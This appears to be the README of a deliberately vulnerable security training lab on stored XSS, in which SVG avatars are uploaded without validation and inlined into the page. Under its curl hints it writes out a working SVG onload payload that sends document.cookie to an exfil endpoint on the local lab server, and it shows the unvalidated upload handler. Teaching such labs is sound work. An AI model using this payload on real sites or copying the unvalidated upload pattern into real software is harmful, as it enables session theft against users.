# SVG Upload Stored XSS — Easy

**Category:** 03-xss
**Stack:** Node.js / Express / jsdom (admin bot)
**Difficulty:** Easy — zero validation on uploaded SVG content

## Real-World Context

`<img src="avatar.svg">` never executes embedded scripts — browsers
treat image-embedded SVGs as opaque pixels, a real and important
security boundary. But plenty of modern apps *inline* SVG avatars
directly into the page's DOM instead, specifically so CSS can restyle
them (recoloring icons via `fill: currentColor` only works this way).
The moment an SVG is inlined rather than loaded as an image, it runs
with the full privileges of the page — and if the SVG came from a user
upload, so does whatever script it contains.

## Objective

AvatarHub accepts any file content as an SVG avatar with no validation,
and inlines it directly into your profile page.

Flag: `FLAG{svg_upload_stored_xss_easy_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 11401
```

Visit: `http://localhost:11401`

## Tools to Use

- **Burp Suite** (Repeater) — upload a payload, view the profile's
  source
- **curl** — upload the payload and trigger/poll the review

## Hints

1. The avatar is inlined via `innerHTML` — same insertion mechanism as
   Lab 2 (Stored XSS), so a plain `<script>` tag won't execute (see
   that lab's notes on why).
2. `<svg onload=...>` fires immediately on insertion, same as before.

## Curl Hints

```bash
curl -s -X POST http://localhost:11401/upload-avatar \
  -H "Content-Type: image/svg+xml" \
  --data-binary '<svg xmlns="http://www.w3.org/2000/svg" onload=fetch("/exfil?stolen="+document.cookie)></svg>'

curl -s http://localhost:11401/flag-for-review
sleep 2
curl -s http://localhost:11401/check-solve
```

## What's Actually Happening (read after solving)

```js
app.post('/upload-avatar', (req, res) => {
  storedAvatarSvg = svg;   // 🚨 stored exactly as uploaded, no validation
});
// later, inlined directly into the page's DOM via innerHTML
```

Treating an uploaded file's content as safe just because it was
submitted through an "avatar upload" feature — rather than as
untrusted user input requiring the same scrutiny as a text comment —
is the whole bug. The fact that it's a *file* doesn't change anything
about how dangerous its content can be once it's rendered as markup.
